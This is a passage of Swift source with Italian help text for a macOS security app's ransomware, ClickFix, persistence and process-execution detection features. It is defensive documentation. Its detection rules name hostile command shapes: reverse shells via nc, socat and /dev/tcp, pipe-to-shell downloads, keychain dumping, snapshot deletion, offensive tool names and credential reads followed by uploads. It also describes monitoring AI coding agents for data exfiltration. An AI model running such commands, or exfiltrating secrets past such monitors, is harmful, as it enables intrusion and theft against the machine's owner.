                • Cosa fa il rilevamento generico: le regole anti-ransomware (come il rilevamento per entropia) mettono in pausa un processo solo quando il processo che scrive o uno dei suoi genitori esegue codice nuovo non installato da alcun pacchetto (messo nell'ultimo giorno in una cartella temporanea, in Download, nella cartella condivisa, su un volume esterno o in una cache). Mettono allora in pausa il processo che esegue quel codice, ciò che ha avviato e la shell interattiva sopra; la pausa dura finché una persona non lo riprende o lo termina. Negli altri casi non fermano alcun processo: interrompono la rete (Air-Gap) e inviano una notifica; per alcuni schemi si limitano a registrare, senza interrompere la rete. Il rilevamento tramite file esca mette in pausa il processo che scriveva se è stato possibile identificarlo.
                • Senza accesso completo al disco: se RoamSwitch non riesce a leggere ciò che è stato scritto, non può confermare che una raffica di riscritture sia cifratura. Registra allora la raffica (`record_only_content_unread` in `get_incident_timeline`) e invia un avviso al giorno; non usa l'Air-Gap né mette in pausa il processo, qualunque sia lo schema degli scrittori. Per far controllare il contenuto, attivi RoamSwitch in Impostazioni di Sistema → Privacy e sicurezza → Accesso completo al disco.
                • Predefinito: si attiva automaticamente alla prima attivazione di Pro. Cronologia degli incidenti tramite lo strumento MCP `get_canary_status`. Provala in sicurezza con «Simulazione difesa ransomware (Modalità test)» nel menu.
                • Quante ne sono state posizionate: la voce di menu mostra «posizionate N/M». Se non se ne è potuta posizionare nessuna, compare ⚠️ con il motivo. Gli honeytoken di credenziali funzionano allo stesso modo e contano i motivi dell’omissione (c’è già un file reale, c’è un collegamento simbolico, scrittura non riuscita) in `placement` di `get_honeytoken_status`.
                """,
                recommendation: "Tienila attiva per proteggere i dati importanti da ransomware sconosciuti, e non eliminare i file esca nascosti."
            ),
            LocalizedEntry(
                id: "feat_ransomware_recovery",
                title: "Ripristino da ransomware (estrarre file da uno snapshot preventivo)",
                summary: "Per tornare allo stato precedente alla cifratura, RoamSwitch crea periodicamente snapshot locali APFS e permette di estrarre solo i file necessari in un altro posto. I file attuali non vengono mai sovrascritti.",
                details: """
                • Snapshot preventivi: creati per impostazione predefinita ogni 6 ore (disattivati / 1 / 3 / 6 / 12 / 24 ore), indipendentemente da qualsiasi rilevamento. Uno snapshot creato dopo un rilevamento può contenere già file cifrati.
                • Snapshot di rilevamento: creati anche quando scatta la guardia delle esche, ma possono contenere file cifrati e non sono consigliati come origine del ripristino.
                • Modalità di conservazione: finché uno snapshot di rilevamento è il più recente (fino a 7 giorni), i nuovi snapshot preventivi e la pulizia di quelli vecchi sono sospesi, per non spingere fuori l'ultima generazione precedente alla cifratura.
                • Estrazione: da «Ripristino da ransomware…» nel menu, i file o le cartelle dello snapshot consigliato (il più recente snapshot preventivo ancora presente) vengono copiati in `~/RoamSwitch-Recovered/<ID dello snapshot>/`. I file esistenti non vengono mai sovrascritti e non è previsto il ripristino dell'intero volume. Il ripristino è sempre manuale.
                • Copie prese subito prima di una scrittura (archivio): quando l'archivio è attivo, il contenuto originale dei file delle cartelle protette (Documenti, Scrivania, Immagini, Download) viene copiato nell'archivio subito prima di ogni riscrittura o eliminazione. Quando lo spazio libero si riduce durante un attacco, macOS può eliminare gli snapshot locali (misurato in una VM: circa 41 secondi dopo l'inizio di una riscrittura più grande dello spazio libero). Per recuperare i file, quindi, estraili prima dalle copie in alto nella finestra «Ripristino da ransomware…» in `~/RoamSwitch-Recovered/vault/`, poi estrai da uno snapshot i file che le copie non coprono. Gli snapshot sono solo un supporto.
                • Limiti: macOS può eliminare da solo gli snapshot locali dopo circa 24 ore (prima se lo spazio libero è poco) e una generazione scomparsa non è utilizzabile. L'estrazione richiede che RoamSwitch sia consentito in Accesso completo al disco (la creazione no).
                • MCP: lo strumento di sola lettura `get_ransomware_recovery_snapshots` mostra l'elenco e il consiglio (non può ripristinare nulla).
                • Pro: Questa finestra (elenco ed estrazione dei file) e lo strumento MCP sono funzioni Pro. La creazione degli snapshot funziona anche senza Pro.
                • Quando la creazione di un’istantanea fallisce (`tmutil localsnapshot` non riesce), il motivo compare nella finestra «Ripristino da ransomware…» e in lastSnapshotError di `get_ransomware_recovery_snapshots`. Dopo tre fallimenti di fila viene inviata una notifica. Scompare dopo un successo.
                """,
                recommendation: "Mantenga attivi gli snapshot preventivi. Se nota un danno, scolleghi prima la rete ed estragga i file dallo snapshot preventivo consigliato, non da quello di rilevamento."
            ),
            LocalizedEntry(
                id: "feat_runtime_threat_containment",
                title: "Disconnessione di rete automatica al rilevamento di malware da XProtect (Pro)",
                summary: "Nel momento in cui XProtect, integrato in macOS, rileva o rimuove effettivamente un malware, la rete viene interrotta con un Air-Gap di emergenza. L'interruzione avviene solo quando l'estensione Endpoint Security di RoamSwitch riceve l'evento di rilevamento o rimozione di XProtect. Un blocco di Gatekeeper su un'app non firmata non interrompe la rete e non viene notificato (resta nella cronologia notifiche).",
                details: """
                • Origine del segnale: l'evento di rilevamento o rimozione di XProtect, ricevuto dall'estensione Endpoint Security di RoamSwitch (un evento strutturato con il nome del malware, il percorso, la versione delle firme e un identificatore dell'incidente). Un evento senza nome del malware non interrompe la rete. Un incidente la interrompe una volta.
                • Se l'estensione non è in esecuzione (prima dell'approvazione, macOS precedente alla 13): la rete non viene interrotta. In alternativa, una sottoscrizione a `/usr/bin/log stream` legge il registro delle decisioni di Gatekeeper, e una riga di verdetto di XProtect (con il nome di un malware e un file) genera una notifica ad alta gravità con quel nome e quel file. Una sola riga del registro non interrompe mai la rete. Se l'estensione è in esecuzione, una riga del registro attende 60 secondi e, se l'evento non arriva, genera la stessa notifica.
                • Attivazione: solo quando arriva l'evento sopra scatta il contenimento Air-Gap (incluso lo spegnimento della radio Wi-Fi), indipendentemente dal livello di fiducia della rete.
                • Differenza con Gatekeeper: gli eventi quotidiani di Gatekeeper, come il blocco di una build non firmata dello sviluppatore stesso, non vengono notificati e restano solo nella cronologia notifiche.
                • Coerenza: condivide la stessa logica di classificazione dell'Audit registro di sicurezza Mac manuale.
                • È un contenimento immediato dopo il rilevamento, non un blocco prima dell'esecuzione.
                • Predefinito: si attiva automaticamente alla prima attivazione di Pro (con un avviso unico che la disconnessione automatica è attiva). Lo stato è disponibile tramite lo strumento MCP `get_runtime_threat_status`; provalo con «Simulazione Air-Gap collegata al rilevamento malware (test)». L'estensione Endpoint Security usata deve essere approvata in Impostazioni di Sistema.
                """,
                recommendation: "Tienila attiva come difesa automatica collegata al motore anti-malware di Apple stesso. Eseguire spesso le tue app non firmate non la attiverà, perché un semplice blocco di Gatekeeper non interrompe mai la rete."
            ),
            LocalizedEntry(
                id: "feat_clickfix_guard",
                title: "Difesa ClickFix — blocco automatico al rilevamento di comandi Terminale sospetti (Pro, disattivata per impostazione predefinita)",
                summary: "Rileva dalla cronologia della shell la tecnica ClickFix, in cui una falsa pagina di verifica o di errore ti induce a incollare ed eseguire tu stesso un comando, e interrompe la rete per fermare un attacco in più fasi in corso.",
                details: """
                • Sorvegliate: solo le righe aggiunte di recente a `~/.zsh_history` e `~/.bash_history` (la cronologia esistente viene ignorata).
                • Pattern: (1) frasi note di reverse shell (condivise con la verifica di firma statica), e (2) doppia indirezione che incanala contenuto decodificato in Base64 direttamente in una shell o in `osascript`. Un semplice `curl ... | bash`, come quello usato da installer legittimi come Homebrew, non viene deliberatamente segnalato.
                • Risposta: contenimento Air-Gap (il Wi-Fi non viene disattivato), ripristinato automaticamente entro al massimo 10 minuti. La notifica consiglia di controllare il portachiavi, le password salvate nel browser e i tuoi portafogli di criptovalute.
                • Eccezione per installer noti: se l'URL nel comando corrisponde a un installer ufficiale noto (rustup, Docker, Homebrew, uv/astral, deno, bun o nvm), viene inviato un avviso solo informativo (ℹ️) invece di interrompere la rete, così una normale installazione da sviluppatore non attiva l'Air-Gap per errore.
                • Perché a posteriori: quando una riga compare nella cronologia, il comando è già stato eseguito, ma interrompere subito la rete può comunque fermare un secondo download in corso, una connessione reverse shell attiva, o un'esfiltrazione di credenziali in atto.
                • Perché Gatekeeper non può impedirlo: è la tua stessa shell legittima che esegue esattamente ciò che hai digitato, quindi nulla nel processo stesso appare insolito.
                • Complemento: la protezione degli appunti (feat_secret_leak_auditor) intercetta il comando al momento della copia, coprendo gli incollaggi in Editor script, Spotlight, e altri luoghi oltre al Terminale.
                • Disattivata per impostazione predefinita: un'interruzione automatica della rete guidata da un'euristica relativamente nuova, quindi opzionale.
                • Quando rileva: con le impostazioni predefinite di zsh, un comando viene scritto nel file della cronologia solo all’uscita della shell, quindi viene rilevato solo dopo la chiusura della scheda di Terminale (misurato; anche il file per sessione `~/.zsh_sessions/*.historynew` che Terminale predispone resta vuoto mentre la shell è aperta). Aggiungendo `setopt INC_APPEND_HISTORY` a `~/.zshrc` il rilevamento avviene subito dopo l’esecuzione. Questo limite è indicato nella finestra di attivazione, nella voce di menu e nelle note di `get_guard_status`.
                • Controllo prima dell’incolla e impostazione di scrittura immediata: se attivo, controlla anche ciò che copi (osserva solo il contatore delle modifiche degli appunti e legge il testo quando cambia; il testo non viene memorizzato e una notifica riporta solo il nome della regola e i primi caratteri). Se il testo potrebbe essere un comando pericoloso, sei avvisato prima di incollarlo e il pulsante «Svuota gli appunti» della notifica lo cancella. Nulla viene svuotato o isolato automaticamente, perché il comando non è ancora stato eseguito. Da macOS 15.4 un’app ha bisogno del permesso per leggere gli appunti; senza di esso non si legge nulla e lo stato indica «Il controllo degli appunti non è consentito». Per il ritardo della cronologia, la voce di menu «Aggiungi a ~/.zshrc l’impostazione di scrittura immediata della cronologia…» aggiunge `setopt INC_APPEND_HISTORY` con il tuo consenso (mostra la riga e il file, copia ~/.zshrc in ~/.zshrc.roamswitch-backup prima di scrivere e può essere annullata).
                """,
                recommendation: "Valuta di attivarla se temi di essere ingannato da false pagine di errore o verifiche per eseguire comandi."
            ),
            LocalizedEntry(
                id: "feat_exec_recorder",
                title: "Registro di esecuzione dei processi (eslogger, solo notifica, Pro, disattivato per impostazione predefinita)",
                summary: "Registra quali programmi si avviano su questo Mac tramite l'estensione Endpoint Security di RoamSwitch (o, se non è utilizzabile, /usr/bin/eslogger di Apple; macOS 13+) e ti avvisa quando un avvio corrisponde a una combinazione sospetta. Non blocca mai un'esecuzione né interrompe la rete; il registro resta su questo Mac.",
                details: """
                • Come funziona: l'helper con privilegi analizza le righe (JSON) degli avvii di processo. Provengono da una di due fonti e ne funziona una sola alla volta. Finché l'estensione Endpoint Security di RoamSwitch (RoamSwitchESClient) esegue il proprio client (l'estensione è approvata e ha l'Accesso completo al disco), l'helper legge le righe che essa scrive, nella forma di eslogger. Altrimenti avvia l'eslogger di macOS (`/usr/bin/eslogger exec fork exit`) come processo figlio e ne legge l'output. Controlla lo stato ogni cinque secondi e passa da solo dall'una all'altra. In entrambi i casi è un'osservazione a posteriori, non un blocco prima dell'esecuzione (quello è un'altra funzione).
                • Registrazione dei processi che aprono file (facoltativa, disattivata per impostazione predefinita, opzione di questo registratore): la notifica indica il processo che ha letto un file di credenziali esca o ha scritto nel file di impostazioni di un agente IA o in un luogo di avvio automatico (PID, padre, comando, firma). L'helper avvia a questo scopo altri due eslogger, uno per `open` e uno per `create rename unlink clone copyfile truncate`. eslogger non può filtrare per percorso e `open` segnala ogni file aperto dal Mac; l'helper si limita quindi a cercare in ogni riga i percorsi sorvegliati, passa le poche righe che corrispondono al parser isolato in una sandbox e scarta subito il resto. Vengono conservati, in memoria per circa tre minuti, solo gli eventi che toccano i file sorvegliati; non viene scritto nulla su disco né inviato altrove. Costa CPU: quello di `open` ha usato circa il 5 % di un core nella misura con un uso normale; quello di creazioni, rinomine ed eliminazioni riceve molti meno eventi e aggiunge pochissimo carico. L'helper misura ciascuno separatamente e, se la media di cinque minuti di uno resta sopra il suo limite, ferma solo quello per 15 minuti, poi 1 ora, poi 6 ore. Il limite è il 12 % di un core per `open` (modificabile nella finestra «Registro di esecuzione dei processi») e il 3 % per l'altro. Lo stato e il carico misurato compaiono nella finestra «Registro di esecuzione dei processi». Il permesso di Accesso completo al disco è lo stesso di questo registratore. Quando il processo non può essere nominato, la notifica ne indica il motivo (disattivata, in pausa per carico, non ancora avviata, non in esecuzione). Finché l'estensione è in funzione, il lato scrittura e il lato `open` sono decisi separatamente e leggono ciascuno dal client dell'estensione, che passa solo gli eventi dei percorsi da osservare (una regola che cerca un nome si applica a `open` solo sotto le cartelle home, /Volumes e /private/tmp). Il limite si misura sul tempo di CPU che l'estensione dedica a quella registrazione (il costo lato kernel non è incluso).
                • Requisiti: macOS 13 o successivo e RoamSwitch consentito in Accesso completo al disco. Senza di esso la finestra mostra «Registrazione delle esecuzioni non disponibile: consenti RoamSwitch in Accesso completo al disco (se non è in elenco, aggiungi /Applications/RoamSwitch.app con «+»)» (o che eslogger non è stato trovato) e non viene fatto altro; non c'è alcun ripiego su un polling continuo. Gli eventi precedenti all'attivazione o all'avvio dell'helper non vengono registrati. La via dell'estensione richiede due cose e funziona solo quando sono presenti entrambe: (1) in Impostazioni di Sistema → Generali → Elementi login ed estensioni, attivare «RoamSwitchESClient» sotto «Estensioni di sicurezza endpoint» (serve la password di un amministratore; con la sola approvazione manca ancora l'Accesso completo al disco); (2) in Impostazioni di Sistema → Privacy e sicurezza → Accesso completo al disco, attivare «com.tetsuharu.RoamSwitch.ESClient.systemextension» (la riga propria dell'estensione, che compare da sola nell'elenco dopo l'approvazione; serve la password di un amministratore e inizia a funzionare entro circa un minuto); con eslogger, va consentito RoamSwitch (la riga dell'app). Finché l'estensione non è utilizzabile, la registrazione passa da eslogger e la finestra ne mostra il motivo.
                • Regole di correlazione (solo notifica, silenziose per impostazione predefinita, ciascuna con ID stabile e tecnica MITRE ATT&CK): shell o interprete di script avviato direttamente da un browser, da Office o da un'app di posta (exec.shell_from_app, T1059); binario non firmato o con firma ad hoc eseguito da /tmp, /private/var/tmp, la cartella temporanea sotto /var/folders, /Users/Shared o con l'attributo di quarantena (exec.untrusted_location, T1204.002); one-liner `sh -c` che passa curl/wget a una shell con un elemento aggravante come URL con IP grezzo, base64, eval, verifica TLS disabilitata o browser come processo padre (exec.pipe_to_shell, T1059.004); `osascript -e` che combina do shell script con base64/eval (exec.osascript_obfuscated, T1059.002); `xattr -d com.apple.quarantine` seguito dall'esecuzione di quel file entro 15 minuti (exec.quarantine_stripped_then_exec, T1553.001); binario non firmato o ad hoc avviato da launchd da un LaunchAgent/LaunchDaemon scritto nelle ultime 24 ore (exec.launchd_untrusted_binary, T1543.001/.004); `security find-generic-password -w` o `dump-keychain` sotto un antenato che non è una shell né è firmato da Apple (exec.keychain_access, T1555.001); un interprete semplice diverso da osascript che esegue una riga `-c`/`-e`/`-Command` che combina base64/eval con un download o una chiamata simile a exec (exec.interpreter_inline_obfuscated, T1059); un binario non firmato da Apple eseguito con DYLD_INSERT_LIBRARIES impostato (exec.dyld_insert_libraries, T1574.006); `tmutil deletelocalsnapshots`/`thinlocalsnapshots` eseguito da qualcosa che non è né RoamSwitch stesso né un processo Apple (exec.ransomware_recovery_tampering, T1490); una riga di comando che indica direttamente un file di credenziali esca collocato da RoamSwitch (come ~/.aws/credentials o ~/.env.backup, riconosciuto dal marcatore al suo interno; i file reali non corrispondono mai e le letture tramite una libreria restano alla sorveglianza degli honeytoken) (exec.honeytoken_path, T1552.001). Altre due regole riguardano gli strumenti di attacco guidati da script o agenti IA (come il backend HexStrike AI): un processo che cerca con which/type 8 o più strumenti di penetration test distinti entro 30 secondi (exec.offensive_tool_inventory, T1595), e un runtime di scripting o un agente di programmazione IA che avvia 3 o più strumenti distinti di questo tipo entro 2 minuti (exec.offensive_tool_burst, T1595). Se una persona digita gli stessi comandi in un terminale, non viene segnalato. Un semplice `curl | sh` digitato in Terminale non viene segnalato di proposito. Viene segnalata anche una reverse shell o bind shell scritta in una riga di comando `sh -c`, o in un nc, ncat o socat avviato direttamente (exec.reverse_shell_argv, T1059.004): un reindirizzamento /dev/tcp o /dev/udp che porta una shell, una pipe mkfifo collegata a nc, telnet, openssl s_client o ssh, `nc -e <shell>`, socat con exec:<shell>, oppure openssl s_client inviato in pipe a una shell. Un semplice controllo di porta come `echo > /dev/tcp/host/22` e un testo che si limita a nominare questi comandi non vengono segnalati.
                • Shell avviata da un account di servizio (exec.shell_from_service, T1505.003): viene inviata una notifica quando un processo di servizio web o applicativo (httpd, nginx, php-fpm, java, tomcat, gunicorn, uwsgi, node e simili), in esecuzione con un account di servizio (`_www` per l'Apache fornito con macOS, `www` per MacPorts e così via), avvia direttamente una shell (sh, bash, zsh e così via) o un comando su una riga di python, perl, ruby o node (-c / -e). È la forma in cui una web shell esegue un comando. Devono corrispondere sia l'account sia il processo di servizio, quindi un server di sviluppo con il proprio account, apachectl, brew services e cron non generano notifiche. Per aggiungere account, esegua `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.ServiceUsers "nome,nome"` e riavvii l'app, oppure disattivi e riattivi il registro di esecuzione dei processi (l'impostazione si limita ad aggiungere all'elenco; `_www` resta). Gli account dei database come `_mysql` e `_postgres` non sono nell'elenco integrato, perché un database avvia shell per conto proprio (archive_command, per esempio). Una web shell che esegue codice dentro il processo del server web senza avviare un programma non viene vista. Quando poi RoamSwitch chiede conferma con «Un’impostazione di rilevamento è stata modificata fuori dall’app», premi «Usa la modifica»; fino ad allora resta in vigore il valore precedente.
                • Dati che escono dal Mac da sotto un agente di codice IA (exec.agent_sensitive_send e exec.agent_sensitive_then_send, T1048): viene inviata una notifica quando un programma di trasferimento avviato sotto un agente di codice IA (claude, codex, gemini, opencode, aider, goose, cursor-agent, openclaw, qwen, crush) invia un file che non deve lasciare il Mac (chiavi SSH e cloud, file .env, i file di accesso dell'agente stesso, dati del browser, cronologia della shell; .env.example, le chiavi pubbliche e i file .pem non contano), oppure contiene un argomento che sembra un segreto. I programmi sono curl e wget con corpo o upload, scp, sftp, rsync, rclone, s3cmd, mc, aws s3 cp/mv/sync verso s3:// e aws s3api put-object, gsutil e gcloud storage verso gs://, az storage blob upload, nc, ncat, socat, telnet e ftp. L'invio di un file ha gravità alta (banner); un valore che sembra un segreto da solo ha gravità media (solo registro). La seconda regola (media) scatta quando un comando sotto lo stesso agente ha letto un file di questo tipo e entro 5 minuti è seguito un invio, anche se l'invio non nomina alcun file (cat ~/.aws/credentials, poi curl -d @-). Un'intestazione Authorization non conta come fuga e un semplice curl GET non è un invio. Limiti: si vedono solo i comandi che l'agente avvia come processi. Non si vedono le letture di file dell'agente stesso, ciò che invia al fornitore del modello, git push e gli ambienti di script che aprono un proprio socket (python -c, node -e); argomenti divisi o codificati possono aggirare i controlli; un agente il cui nome di processo è node non viene riconosciuto. Solo notifica: la rete non viene mai isolata.
                • Un tunnel ssh senza terminale (exec.ssh_remote_forward, T1572): notificato con gravità media (questa regola mostra un banner anche a media; non attiva mai un Air-Gap né un blocco della porta) quando ssh chiede un inoltro remoto (-R, RemoteForward) o dinamico (-D, DynamicForward) e il processo non ha un terminale (macOS non gli riporta un terminale di controllo) oppure è stato avviato da launchd. Un inoltro remoto apre a qualcuno dall'esterno una strada verso questo Mac, o la rete dietro di esso, attraverso la connessione aperta dal Mac stesso. Un firewall che ferma solo le connessioni in entrata non lo vede. Lo stesso ssh -R digitato in Terminale ha un terminale e non viene notificato. Gli inoltri locali (-L) non sono coperti. Limiti: i tunnel che non sono ssh (chisel, frp, ngrok e simili) e un RemoteForward scritto solo in ~/.ssh/config (non compare nella riga di comando) non sono visti da questa regola. Un -R chiesto da chi è entrato in questo Mac via SSH non avvia alcun programma qui, quindi questa regola non lo vede; la Protezione anomalie porte (Pro) lo segnala dall'ascolto aperto dal processo della sessione (sshd-session), anche su 127.0.0.1.
                • La stessa operazione ripetuta più volte sotto un agente IA (exec.agent_repeat, T1059; opzionale, disattivata per impostazione predefinita): viene inviata una notifica di gravità media quando lo stesso tipo di operazione viene eseguito molte volte in poco tempo sotto un agente di programmazione IA. Si contano solo ssh, sudo o doas, curl o wget verso un altro host, la lettura di un file di credenziali e git push; la stessa operazione significa lo stesso programma e gli stessi argomenti, con maiuscole, spazi e cifre unificati (`ssh web01` e `ssh web02` sono una sola). Si conta la stessa operazione, non un fallimento: non si guarda se ogni esecuzione sia riuscita. Per attivarla, esegua `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.AgentRepeat -bool true`; il numero (da 3 a 1000, predefinito 6) è `RoamSwitch.ExecRule.AgentRepeatCount` e la finestra in secondi (da 30 a 86400, predefinito 600) è `RoamSwitch.ExecRule.AgentRepeatWindowSecs`. Poi riavvii l'app, oppure disattivi e riattivi il registro di esecuzione dei processi. I normali cicli, come test o compilazioni ripetuti, non vengono contati, ma una distribuzione su più host o un ciclo di attesa di un lavoro remoto è la stessa operazione nei numeri e notifica. Solo notifica; non contiene nulla. Quando poi RoamSwitch chiede conferma con «Un’impostazione di rilevamento è stata modificata fuori dall’app», premi «Usa la modifica»; fino ad allora resta in vigore il valore precedente.
                • Un programma che non è di Apple viene eseguito con il nome o l'identificatore di firma di un programma Apple (exec.name_masquerade, T1036): viene notificato quando l'identificatore di firma inizia con com.apple. ma il programma non è un binario di piattaforma Apple né è firmato dal team di Apple, oppure quando un file con il nome di un processo di sistema (launchd, WindowServer, ...) viene eseguito fuori dalle posizioni di sistema (high se non firmato o con firma ad hoc, altrimenti medium). Non viene giudicato nelle cartelle di sistema, in /Applications, /usr/local e /opt/homebrew.
                • Ripetizioni: un rilevamento con la stessa regola, lo stesso programma e lo stesso processo padre non viene notificato di nuovo per cinque minuti dopo il primo. Resta registrato ed entra nella cronologia degli incidenti con l'indicazione «(ripetizione dello stesso rilevamento entro 5 minuti; non notificata)». In quei cinque minuti si conservano fino a 20 ripetizioni dello stesso rilevamento.
                • Avvisi: una notifica (Pro) più una voce nella cronologia degli incidenti (origine execRecorder, azione «solo notifica»). Un avviso non attiva mai da solo l'air-gap né altri isolamenti.
                • Archiviazione: JSON Lines segmentato in /Library/Application Support/RoamSwitch/exec_log (leggibile solo da root: 0700/0600, perché le righe di comando possono contenere segreti; app, visualizzatore e server MCP leggono solo tramite l’helper privilegiato), 200 MB / 14 giorni per impostazione predefinita (modificabile; le ultime 72 ore sono conservate fino a 4 volte la dimensione finché il disco ha più del 5% e di 1 GB liberi), rotazione sicura in caso di crash. I segmenti sono concatenati con hash per rilevare segmenti eliminati, modificati o troncati («Verifica catena»); rileva le manomissioni ma non le impedisce. Le variabili d'ambiente non vengono mai registrate, ma gli argomenti della riga di comando possono contenere segreti.
                • Controllo del carico: coda limitata che scarta le righe più vecchie in caso di sovraccarico (contate e mostrate), riavvii con backoff esponenziale; disattivandola, eslogger viene fermato del tutto.
                • L'elenco degli strumenti di attacco di exec.offensive_tool_inventory ed exec.offensive_tool_burst ora comprende anche chisel, ligolo, ligolo-ng, suo5, stowaway, iox, venom, mimikatz, certipy, rubeus, kerbrute, bloodhound, sharphound, sliver, havoc, godzilla, behinder, antsword, weevely, fscan, gogo, ehole, oneforall, ksubdomain, dnsx, subzy, tlsx, cdncheck e gli strumenti impacket. frp, nps, ngrok e ssh sono esclusi di proposito, perché si usano ogni giorno. exec.offensive_tool_burst ora copre anche i programmi il cui eseguibile si trova in /Users, /tmp, /private/tmp, /var/folders e posti simili (agenti scritti in Go o Rust che avviano da soli gli strumenti). Un programma avviato da un terminale, ssh o login resta escluso.
                • Visualizzazione ed esportazione: menu → Protezione dal malware → «Registro di esecuzione dei processi…» (ricerca, albero dei processi, esportazione in JSON Lines). Strumenti MCP `search_exec_events` e `get_process_tree` (Pro, sola lettura). Sicurezza dell'output: percorsi, argomenti e ID di firma dei processi sono controllabili da un attaccante, quindi gli strumenti rimuovono i caratteri di controllo, limitano ogni stringa a 300 caratteri, mascherano con **** i formati di segreti noti e i valori delle opzioni con nome segreto, e aggiungono dopo il JSON un secondo blocco di testo che li segnala come dati esterni non attendibili. Anche il testo di ricerca (`query`) viene confrontato solo con la riga di comando già mascherata (un valore mascherato non può mai essere trovato cercando), deve avere almeno 3 caratteri e le ricerche testuali hanno un limite di frequenza per sessione, quindi non è possibile sondare un segreto carattere per carattere. Il visualizzatore dell'app cerca invece nel vostro registro in modo completo.
                """,
                recommendation: "Attivala se vuoi una cronologia delle esecuzioni per l'analisi degli incidenti, consentendo prima RoamSwitch in Accesso completo al disco. Considera gli avvisi come indizi da verificare nel registro, non come prova di compromissione."
            ),
            LocalizedEntry(
                id: "feat_persistence_monitor_guard",
                title: "Monitora le nuove registrazioni di avvio automatico (LaunchAgent / LaunchDaemon) (Pro)",
                summary: "Sorveglia in tempo reale le nuove registrazioni di LaunchAgent / LaunchDaemon e ti avvisa quando una di esse avvia direttamente una shell o un interprete di script, oppure registra un eseguibile con una firma non valida. Ti avvisa anche quando compare una riga sospetta in un punto che si esegue da solo, come un file di avvio della shell.",
                details: """
                • Sorvegliate: `~/Library/LaunchAgents`, `/Library/LaunchAgents` e `/Library/LaunchDaemons` tramite FSEvents (antirimbalzo di circa 1,5 secondi).
                • Criterio: i ladri di informazioni recenti ottengono la persistenza facendo eseguire a un `/bin/bash` o `/usr/bin/osascript` validamente firmato da Apple uno script nascosto in Base64. Poiché la firma dell'interprete stesso è valida, qualsiasi registrazione che avvia un interprete nudo viene trattata come sospetta indipendentemente dalla firma, e i suoi argomenti di script passano anche dalla verifica di firma statica. Vengono segnalati anche eseguibili non firmati o con firma non valida. I wrapper di Homebrew services sono esentati.
                • Solo rilevamento: senza il permesso EndpointSecurity, la scrittura del plist non può essere impedita. Viene valutata e segnalata entro circa 1,5 secondi dalla scrittura.
                • Controllati anche (punti che si eseguono da soli): file di avvio della shell (`~/.zshrc`, `~/.zshenv`, `~/.zprofile`, `~/.zlogin`, `~/.zlogout`, `~/.bashrc`, `~/.bash_profile`, `~/.bash_login`, `~/.profile`, `~/.bash_logout`, `~/.config/fish/config.fish`, `~/.config/fish/conf.d/*.fish`, `/etc/zshrc`, `/etc/zshenv`, `/etc/zprofile`, `/etc/zlogin`, `/etc/profile`, `/etc/bashrc`), `~/.ssh/rc` e `/etc/ssh/sshrc`, script periodici (`/etc/periodic/{daily,weekly,monthly}`, `/usr/local/etc/periodic/*`, `/etc/{daily,weekly,monthly}.local`; solo dove esistono), le cartelle dove si tengono gli hook di git (`~/.git-templates/hooks`, `~/.config/git/hooks`, gli `.git/hooks` delle copie di lavoro fino a quattro livelli sotto la cartella home (al massimo 400) e la cartella indicata da `core.hooksPath`; solo hook eseguibili, mai `*.sample`; dentro Desktop, Documents, Downloads e Library non si cerca, salvo nelle cartelle di progetto che ha registrato; un sottomodulo o un worktree collegato, il cui `.git` è un file, viene seguito fino alla vera directory git (`.git/modules/<nome>/hooks`, oppure il `.git/hooks` del repository principale che un worktree collegato condivide), e una cartella condivisa viene controllata una sola volta; le copie di lavoro oltre la 400ª non vengono controllate, e allora `get_guard_status` mostra persistenceMonitor come partial e `scopeLimited` a true nei suoi readers), gli hook di login/logout (LoginHook / LogoutHook in `/Library/Preferences/com.apple.loginwindow.plist`) e gli script di Folder Action (`~/Library/Scripts/Folder Action Scripts` e `/Library/Scripts/Folder Action Scripts`; l'AppleScript compilato viene letto con osadecompile, i bundle `.scptd` non vengono letti). Controllo ogni 5 secondi; il primo passaggio registra soltanto ciò che c'è già e non segnala nulla. `emond` non è coperto.
                • File di avvio di Python: vengono controllati anche i file che Python esegue da sé a ogni avvio. Sono i file `.pth`, `sitecustomize.py` e `usercustomize.py` nelle cartelle site di Python e negli ambienti virtuali sotto la cartella home (cercati fino a quattro cartelle di profondità e di nuovo ogni minuto; Desktop, Documents, Downloads e Library sono saltate), e il modulo che un file `.pth` importa dalla propria cartella. Viene segnalato solo il codice che legge tre o più tipi di archivi di credenziali, decodifica dati e li esegue direttamente, scarica contenuti e li esegue direttamente, o ha la forma di una reverse shell; un modulo che nasconde le sue stringhe non viene visto.
                • Valutazione (i punti sopra): viene segnalata solo una riga con la forma di una reverse shell, di decodifica ed esecuzione, di download ed esecuzione o dell'esecuzione di un programma da una cartella temporanea (`/tmp`, `/var/folders`, ecc.). Una nuova riga normale non viene segnalata. I file di avvio della shell, `~/.ssh/rc` e gli hook di git sono modificati di continuo dal proprietario: una riga sospetta già presente non viene segnalata di nuovo, solo una nuova. Un hook di login/logout viene segnalato per il solo fatto di essere impostato.
                • Predefinito: attiva per impostazione predefinita con Pro. Attiva/disattiva sotto «Protezione malware» → «Monitora le nuove registrazioni di avvio automatico (LaunchAgent/Daemon) (Pro)».
                """,
                recommendation: "Se ricevi un avviso di registrazione sconosciuta, esamina il plist mostrato nella notifica ed eliminalo se non lo riconosci. Subito dopo l'installazione di un'app legittima, di solito è innocuo. Per un avviso su un file di avvio o simili, controlla la riga mostrata nella notifica ed eliminala se non la riconosci."
            ),
            LocalizedEntry(
                id: "feat_web_worker_crash_guard",
                title: "Monitorare i crash dei worker del server web (Pro)",
                summary: "Ti avvisa quando i worker di nginx, Apache o PHP-FPM vanno in crash ripetutamente in poco tempo. Il processo master sostituisce ogni worker, quindi nessun altro controllo se ne accorge.",
                details: """
                • Cosa viene controllato: i log degli errori di nginx, Apache e PHP-FPM (Homebrew e quello integrato in macOS) e ogni `error_log` indicato nella configurazione di nginx o PHP-FPM. Ogni 5 secondi vengono lette solo le righe aggiunte dall'ultima lettura.
                • Criterio: tre terminazioni in cinque minuti per un segnale di crash (SIGSEGV, SIGABRT, SIGBUS, SIGILL, SIGFPE). SIGKILL e simili non contano.
                • Solo notifica: una volta per server all'ora; nulla viene fermato o bloccato.
                • Predefinito: attivo con Pro.
                • Stato: non c’è un interruttore; parte con l’app. Il numero di registri seguiti compare nella finestra «Impostazioni delle regole per web shell…» del menu. Senza alcun registro da seguire (per esempio un Mac senza server web) non si sorveglia nulla e webWorkerCrashWatch in `get_guard_status` è off (motivo log_not_found). La notifica è solo Pro.
